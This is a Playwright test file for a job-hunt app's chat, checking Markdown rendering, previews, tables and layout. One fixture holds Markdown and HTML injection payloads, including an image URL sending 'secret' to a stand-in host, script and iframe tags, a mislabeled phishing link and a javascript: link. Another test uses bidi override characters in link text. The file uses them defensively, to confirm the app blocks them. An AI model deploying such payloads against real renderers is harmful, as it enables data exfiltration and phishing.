import { expect, test, type APIRequestContext, type Locator, type Page } from '@playwright/test';
import { patientMenus } from './support';

test.beforeEach(({ page }) => patientMenus(page));

// Markdown in the chat and its preview, against the real API with the fake chat model: it answers `Fake reply about <company>: <question>`, so any
// Markdown sent comes back. A block (table, list, fence) starts after a first line, or the prefix would break it.
const H = { 'x-job-hunt': '1' };
const WAIT = { timeout: 30_000 };
const added: number[] = [];
test.afterAll(async ({ request }) => {
  for (const id of added) await request.patch(`/api/jobs/${id}`, { headers: H, data: { archived: true } });
});

async function seed(request: APIRequestContext, company: string, ...asked: string[]) {
  const made = await request.post('/api/jobs/manual', { headers: H, data: { company, title: 'Engineer', description: `Company: ${company}\nBuild services.` } });
  expect(made.ok()).toBe(true);
  const { created: { id } } = (await made.json()) as { created: { id: number } };
  added.push(id);
  for (const text of asked) await say(request, id, text);
  return id;
}
/** A question answered and saved: the reply's body ends once both rows are in. */
const say = async (request: APIRequestContext, id: number, text: string) => expect((await request.post(`/api/jobs/${id}/chat`, { headers: H, data: { text } })).ok()).toBe(true);

const chat = (page: Page) => page.getByRole('region', { name: 'Chat' });
const messages = (page: Page) => chat(page).getByRole('region', { name: 'Messages' });
const answer = (page: Page) => messages(page).locator('[data-answer]').last();
/** The box itself, also while a preview hides it from roles. */
const box = (page: Page) => chat(page).locator('textarea[aria-label="Message"]');
const send = (page: Page) => chat(page).getByRole('button', { name: 'Send', exact: true });
const previewIcon = (page: Page) => chat(page).getByRole('button', { name: 'Preview', exact: true });
const backIcon = (page: Page) => chat(page).getByRole('button', { name: 'Back to writing' });
const preview = (page: Page) => chat(page).getByRole('region', { name: 'Preview', exact: true });
const bounds = async (of: Locator) => (await of.boundingBox())!;
/** A pressed button sinks 1 px and rises again, up to 0.3 s after a tap: read a box only once nothing on it is pressed or moving. */
const atRest = async (of: Locator) => {
  await expect.poll(() => of.evaluate((e) => !e.matches(':active') && !e.getAnimations().length)).toBe(true);
  return bounds(of);
};
/** In whole pixels: a phone's scaling moves a box by hundredths. */
const place = async (of: Locator) => Object.values(await atRest(of)).map(Math.round);

async function open(page: Page, id: number) {
  await page.goto(`/?job=${id}&chat=${id}`);
  await expect(box(page)).toBeVisible(WAIT);
}
const ask = async (page: Page, text: string) => {
  await box(page).fill(text);
  await expect(send(page)).toBeEnabled(WAIT);
  await box(page).press('Enter');
};
/** The page's own sends are answered by the test, a piece at a time (the fake model can only stop for 30 s). Before goto. */
const byHand = (page: Page) => page.addInitScript(() => {
  const w = window as typeof window & { say: (t: string) => void; end: () => void };
  const real = window.fetch.bind(window);
  window.fetch = (input, init) => {
    if (init?.method !== 'POST' || !/\/api\/jobs\/\d+\/chat$/.test(String(input))) return real(input, init);
    const bytes = new TextEncoder();
    const body = new ReadableStream<Uint8Array>({ start(c) { w.say = (t) => c.enqueue(bytes.encode(t)); w.end = () => c.close(); } });
    return Promise.resolve(new Response(body, { headers: { 'content-type': 'text/plain' } }));
  };
});
const arrive = async (page: Page, text: string) => {
  await page.waitForFunction(() => 'say' in window);
  await page.evaluate((t) => (window as typeof window & { say: (t: string) => void }).say(t), text);
};

const HOSTILE = `Look:

![seen](http://hostile.example/p.png?d=secret)
<img src="http://hostile.example/a.png">
<iframe src="http://hostile.example/frame"></iframe>
<script src="http://hostile.example/x.js"></script>
<form action="http://hostile.example/f"><input></form>

[apply.acme.com](https://hostile.example/login) and [click](javascript:alert(1))`;
const TABLE = `The table:\n\n| ${Array.from({ length: 6 }, (_, c) => `Column heading ${c}`).join(' | ')} |\n|${'---|'.repeat(6)}\n${Array.from({ length: 60 }, (_, r) => `| row ${r} | b | c | d | e | f |`).join('\n')}`;
const WORDS = Array.from({ length: 50 }, (_, i) => `Line ${i}: I have run services like yours and liked it.`);
const DRAFT = `Here it is:\n\n\`\`\`answer\n**Hello** team,\n\n${WORDS.join('\n')}\n\`\`\``;
const DRAFT_SHOWN = `Hello team,\n\n${WORDS.join('\n')}`;

for (const [size, use] of [['desktop', { viewport: { width: 1440, height: 900 } }], ['phone', { viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true }]] as const) {
  test.describe(`${size} size`, () => {
    test.use(use);
    const press = (of: Locator) => (size === 'phone' ? of.tap() : of.click());

    test('a hostile message asks nothing of its host, makes no element of its HTML and marks the link that goes elsewhere', async ({ page, request }) => {
      const id = await seed(request, `Mdown Hostile ${size}`, HOSTILE);
      const asked: string[] = [];
      page.on('request', (r) => { if (r.url().includes('hostile.example')) asked.push(r.url()); });
      await page.route(/hostile\.example/, (r) => r.abort());
      await open(page, id);
      await expect(answer(page).getByText('Image not loaded:')).toBeVisible(WAIT);
      await expect(answer(page)).toContainText('<img src="http://hostile.example/a.png">');
      await expect(messages(page).locator('img, iframe, form, script, input')).toHaveCount(0);
      await expect(answer(page).locator('[data-address][data-warn="goes"]')).toHaveText('goes to hostile.example/login');
      await expect(messages(page).locator('a[href^="javascript"]')).toHaveCount(0);
      await page.waitForTimeout(500);
      expect(asked).toEqual([]);
      // The listener can see such a request.
      await page.evaluate(() => { new Image().src = 'http://hostile.example/probe'; });
      await expect.poll(() => asked).toEqual(['http://hostile.example/probe']);
    });

    test('a wide table of 60 rows scrolls inside itself, not the page, and keeps its header', async ({ page, request }) => {
      const id = await seed(request, `Mdown Table ${size}`, TABLE);
      await open(page, id);
      const table = answer(page).getByRole('region', { name: 'Table' });
      await expect(table).toBeVisible(WAIT);
      const got = await table.evaluate((e) => {
        e.scrollTo(9999, 9999);
        const pane = e.closest('[role="region"][aria-label="Messages"]')!;
        return {
          sideways: e.scrollLeft > 0, down: e.scrollTop > 0, header: Math.round(e.querySelector('th')!.getBoundingClientRect().top - e.getBoundingClientRect().top),
          high: e.getBoundingClientRect().height <= Math.min(440, innerHeight * 0.6) + 2,
          pane: pane.scrollWidth <= pane.clientWidth, page: document.documentElement.scrollWidth <= innerWidth && document.documentElement.scrollHeight <= innerHeight,
        };
      });
      expect(got).toEqual({ sideways: true, down: true, header: 1, high: true, pane: true, page: true });
    });

    test('a draft card of 500 words copies as shown, with its copy icon still in view at its end', async ({ page, request, context }) => {
      await context.grantPermissions(['clipboard-read', 'clipboard-write']);
      const id = await seed(request, `Mdown Draft ${size}`, DRAFT);
      await open(page, id);
      const card = answer(page).locator('section');
      await expect(card.locator('[data-draft]')).toHaveText(DRAFT_SHOWN, { ...WAIT, useInnerText: true });
      await card.evaluate((e) => e.scrollIntoView({ block: 'end' }));
      const [pane, whole] = [await bounds(messages(page)), await bounds(card)];
      expect(whole.y, 'the card begins above the pane').toBeLessThan(pane.y - 50);
      const copy = card.getByRole('button', { name: 'Copy draft' });
      const icon = await bounds(copy);
      expect(icon.y).toBeGreaterThanOrEqual(pane.y - 1);
      expect(icon.y + icon.height).toBeLessThanOrEqual(pane.y + pane.height);
      await press(copy);
      await expect(card.getByRole('status')).toHaveText('Copied');
      expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(DRAFT_SHOWN);
    });

    test('the preview comes and goes by each way, keeps the caret, moves nothing, and sends', async ({ page, request }) => {
      const id = await seed(request, `Mdown Preview ${size}`);
      await open(page, id);
      await box(page).fill('one **two** three');
      await expect(send(page)).toBeEnabled(WAIT);
      const places = async (icon: Locator) => [await place(box(page).locator('xpath=../..')), await place(icon), await place(send(page))];
      const backs: [string, () => Promise<unknown>, string?][] = [
        ['the icon', () => press(backIcon(page))],
        ['a press on the preview', () => press(preview(page).locator('strong'))],
        ['Escape', () => page.keyboard.press('Escape')],
        ['Enter on the preview', () => preview(page).press('Enter')],
        ['typing', () => page.keyboard.type('X'), 'oneX **two** three'],
      ];
      for (const [how, back, value = 'one **two** three'] of backs) {
        await box(page).fill('one **two** three');
        await box(page).evaluate((e: HTMLTextAreaElement) => { e.focus(); e.setSelectionRange(3, 3); });
        const writing = await places(previewIcon(page));
        await press(previewIcon(page));
        await expect(preview(page).locator('strong'), how).toHaveText('two');
        expect(await places(backIcon(page)), how).toEqual(writing);
        await back();
        await expect(preview(page), how).toHaveCount(0);
        await expect(box(page), how).toBeFocused();
        await expect(box(page), how).toHaveValue(value);
        expect(await box(page).evaluate((e: HTMLTextAreaElement) => e.selectionStart), how).toBe(value.indexOf(' '));
      }
      await box(page).fill('sent **from** the preview');
      await press(previewIcon(page));
      await press(send(page));
      await expect(answer(page).locator('strong')).toHaveText('from', WAIT);
      await expect(preview(page)).toHaveCount(0);
      await expect(box(page)).toHaveValue('');
    });

    test('a press up to 40 px right of the preview icon sends nothing', async ({ page, request }) => {
      const id = await seed(request, `Mdown Near ${size}`);
      await open(page, id);
      await box(page).fill('not yet');
      await expect(send(page)).toBeEnabled(WAIT);
      let posts = 0;
      page.on('request', (r) => { if (r.method() === 'POST' && r.url().endsWith(`/jobs/${id}/chat`)) posts++; });
      for (const previewing of [false, true]) {
        for (const off of [1, 10, 20, 30, 40]) {
          if (previewing !== (await preview(page).count() === 1)) await press(previewing ? previewIcon(page) : backIcon(page));
          const icon = await atRest(previewing ? backIcon(page) : previewIcon(page));
          const [x, y] = [icon.x + icon.width + off, icon.y + icon.height / 2];
          await (size === 'phone' ? page.touchscreen.tap(x, y) : page.mouse.click(x, y));
          await page.waitForTimeout(100);
          await expect(box(page), `${off} px, previewing ${previewing}`).toHaveValue('not yet');
        }
      }
      expect(posts).toBe(0);
      // The counter can see a send.
      await press(send(page));
      await expect.poll(() => posts).toBe(1);
    });
  });
}

test('words selected in an arriving list stay selected as more arrives, as the list turns loose and when it is saved', async ({ page, request }) => {
  const company = 'Mdown Select';
  const id = await seed(request, company);
  await byHand(page);
  await open(page, id);
  const q = 'so:\n\n- first line of words and more\n\n- second item';
  await ask(page, q);
  await arrive(page, `Fake reply about ${company}: so:\n\n- first line of words`);
  await expect(answer(page).locator('li')).toHaveText('first line of words');
  await answer(page).locator('li').evaluate((p) => {
    const text = document.createTreeWalker(p, NodeFilter.SHOW_TEXT).nextNode()!;
    const range = document.createRange();
    const at = text.textContent!.indexOf('line of');
    range.setStart(text, at);
    range.setEnd(text, at + 'line of'.length);
    getSelection()!.removeAllRanges();
    getSelection()!.addRange(range);
  });
  const picked = () => page.evaluate(() => getSelection()!.toString());
  await arrive(page, ' and more\n\n- second item');
  await expect(answer(page).locator('li')).toHaveCount(2);
  expect(await picked()).toBe('line of');
  // The server saves the same answer, then the stream ends: the saved row takes the arriving one's place.
  await say(request, id, q);
  await page.evaluate(() => (window as typeof window & { end: () => void }).end());
  await expect(chat(page).locator('[data-side="assistant"]').getByRole('button', { name: 'Copy message' })).toBeVisible(WAIT);
  expect(await picked()).toBe('line of');
});

test("an arriving answer's cursor is on the last words of a paragraph or a list, and under a card", async ({ page, request }) => {
  const id = await seed(request, 'Mdown Cursor');
  await byHand(page);
  await open(page, id);
  await ask(page, 'go');
  const live = messages(page).locator('[data-live]');
  const cursors = () => live.evaluate((e) => {
    const caret = e.querySelector('[data-caret]')!;
    const card = e.querySelector('section');
    return {
      after: [...e.querySelectorAll('*')].filter((x) => getComputedStyle(x, '::after').content !== 'none').map((x) => `${x.tagName} ${x.textContent}`),
      own: getComputedStyle(caret).display === 'none' ? 'hidden' : card && caret.getBoundingClientRect().top >= card.getBoundingClientRect().bottom ? 'under the card' : 'shown',
    };
  });
  await arrive(page, 'Para one\n\nPara two');
  await expect.poll(cursors).toEqual({ after: ['P Para two'], own: 'hidden' });
  await arrive(page, '\n\n- first\n- second');
  await expect.poll(cursors).toEqual({ after: ['P second'], own: 'hidden' });
  await arrive(page, '\n\n```answer\nDear team\n```\n');
  await expect.poll(cursors).toEqual({ after: [], own: 'under the card' });
});

test('each address stands right after its own link, whatever the direction of the words around and in it', async ({ page, request }) => {
  const [a, b] = ['[apply](https://one.example/a)', '[send](https://two.example/b)'];
  const lines = [`שלום ${a} עולם ${b} תודה`, `${a}\u2029שלום ${b}`, `שלום [שלום\nעולם](https://one.example/a) עולם ${b}`, `[\u2069\u2069\u202Eapply](https://one.example/a) \u2067${b}`];
  const id = await seed(request, 'Mdown Bidi', `See:\n\n${lines.join('\n\n')}`);
  await page.setViewportSize({ width: 1440, height: 900 });
  await open(page, id);
  await expect(answer(page).locator('[data-address]')).toHaveCount(8, WAIT);
  const got = await answer(page).evaluate((e) => [...e.querySelectorAll('[data-address]')].map((address) => {
    const link = address.parentElement!.querySelector('a')!;
    const r = address.getClientRects()[0];
    // Words from right to left are drawn in pieces, the last one leftmost: the link ends at its rightmost piece on the address's line.
    const ends = [...link.getClientRects()].filter((l) => Math.abs(l.top - r.top) < 4).map((l) => l.right);
    const gap = r.left - Math.max(...ends); // with no piece there, the address wrapped to the next line
    return [new URL(link.href).host === address.querySelector('span')!.textContent, !ends.length || (gap >= 0 && gap < 12)];
  }));
  expect(got).toEqual(Array(8).fill([true, true]));
});

test('the number of a list item is whole, however long', async ({ page, request }) => {
  const id = await seed(request, 'Mdown Numbers', 'Years:\n\n2024. I joined\n2025. I left');
  await open(page, id);
  const list = answer(page).locator('ol');
  await expect(list.locator('li')).toHaveCount(2, WAIT);
  const [room, needed] = await list.evaluate((e) => {
    const pen = document.createElement('canvas').getContext('2d')!;
    pen.font = getComputedStyle(e).font;
    return [parseFloat(getComputedStyle(e).paddingLeft), pen.measureText('2025. ').width];
  });
  expect(room).toBeGreaterThanOrEqual(needed);
});

for (const [width, height] of [[1440, 900], [1000, 800]] as const) {
  test(`at ${width}x${height} a long chat makes the page no taller, and the wheel past its end does not move the page`, async ({ page, request }) => {
    const id = await seed(request, `Mdown Long ${width}`, ...Array.from({ length: 12 }, (_, i) => `question ${i} with some words`));
    await page.setViewportSize({ width, height });
    await open(page, id);
    await expect(messages(page).locator('[data-side]')).toHaveCount(24, WAIT);
    const tall = () => page.evaluate(() => document.documentElement.scrollHeight - innerHeight);
    expect(await tall()).toBeLessThanOrEqual(0);
    const pane = await bounds(messages(page));
    await page.mouse.move(pane.x + pane.width / 2, pane.y + pane.height / 2);
    for (let i = 0; i < 5; i++) await page.mouse.wheel(0, 2000);
    await page.waitForTimeout(500);
    expect(await messages(page).evaluate((e) => Math.round(e.scrollHeight - e.scrollTop - e.clientHeight))).toBeLessThanOrEqual(1);
    expect(await page.evaluate(() => [scrollY, document.documentElement.scrollTop, document.body.scrollTop])).toEqual([0, 0, 0]);
    expect((await bounds(messages(page))).y).toBe(pane.y);
    expect(await tall()).toBeLessThanOrEqual(0);
  });
}

test('a refused copy says so and stays in view with the mouse away', async ({ page, request }) => {
  const id = await seed(request, 'Mdown Refused', 'hello');
  await page.addInitScript(() => { navigator.clipboard.writeText = () => Promise.reject(new Error('refused')); });
  await page.setViewportSize({ width: 1440, height: 900 });
  await open(page, id);
  for (const side of ['user', 'assistant']) {
    const meta = messages(page).locator(`[data-side="${side}"]`);
    const away = async () => {
      await page.mouse.move(0, 0);
      await page.evaluate(() => (document.activeElement as HTMLElement | null)?.blur());
      await page.waitForTimeout(400); // past the fade
      return meta.evaluate((e) => getComputedStyle(e).opacity);
    };
    expect(await away(), `${side}, before`).toBe('0');
    await meta.getByRole('button', { name: 'Copy message' }).click();
    await expect(meta.getByRole('status')).toHaveText("Couldn't copy");
    expect(await away(), `${side}, refused`).toBe('1');
  }
});

test('code and table heads in your own message and in the preview stand out from their gray box', async ({ page, request }) => {
  const text = 'Run `this`:\n\n```sh\nnpm test\n```\n\n| a | b |\n|---|---|\n| 1 | 2 |';
  const id = await seed(request, 'Mdown Gray', text);
  await page.setViewportSize({ width: 1440, height: 900 });
  await open(page, id);
  /** Each mark's colour against the first colour behind it. */
  const same = (of: Locator) => of.evaluate((root) => {
    const bg = (e: Element) => getComputedStyle(e).backgroundColor;
    const marks = [...root.querySelectorAll('code, pre, th')];
    return [marks.length, ...marks.filter((m) => {
      let p = m.parentElement!;
      while (bg(p) === 'rgba(0, 0, 0, 0)') p = p.parentElement!;
      return bg(m) === 'rgba(0, 0, 0, 0)' || bg(m) === bg(p);
    }).map((m) => m.tagName)];
  });
  const mine = messages(page).locator('.rounded-xl.bg-muted');
  await expect(mine.locator('th')).toHaveCount(2, WAIT);
  expect(await same(mine)).toEqual([4]);
  await box(page).fill(text);
  await previewIcon(page).click();
  expect(await same(preview(page))).toEqual([4]);
});

for (const [width, height] of [[844, 390], [320, 256]] as const) {
  test.describe(`${width}x${height}`, () => {
    test.use({ viewport: { width, height }, hasTouch: true, isMobile: true });
    test('Preview stands left of the text and Send right, nothing cut, with two lines of messages', async ({ page, request }) => {
      const id = await seed(request, `Mdown Short ${width}`, 'pay');
      await open(page, id);
      await box(page).fill('a **short** question');
      await expect(send(page)).toBeEnabled(WAIT);
      const [left, text, right] = [await bounds(previewIcon(page)), await bounds(box(page)), await bounds(send(page))];
      expect(left.x + left.width).toBeLessThanOrEqual(text.x + 0.5);
      expect(right.x).toBeGreaterThanOrEqual(text.x + text.width - 0.5);
      for (const of of [previewIcon(page), box(page), send(page)]) {
        expect(await of.evaluate((e) => {
          const b = e.getBoundingClientRect();
          return b.left >= 0 && b.top >= 0 && b.right <= innerWidth + 0.5 && b.bottom <= innerHeight + 0.5 && e.contains(document.elementFromPoint(b.x + b.width / 2, b.y + b.height / 2));
        })).toBe(true);
      }
      expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
      const lines = await messages(page).evaluate((m) => {
        const bottom = document.querySelector('[data-chat] textarea')!.closest('.sticky')!.getBoundingClientRect().top;
        return (Math.min(m.getBoundingClientRect().bottom, bottom) - Math.max(0, m.getBoundingClientRect().top)) / parseFloat(getComputedStyle(m).lineHeight);
      });
      expect(lines).toBeGreaterThanOrEqual(2);
    });
  });
}
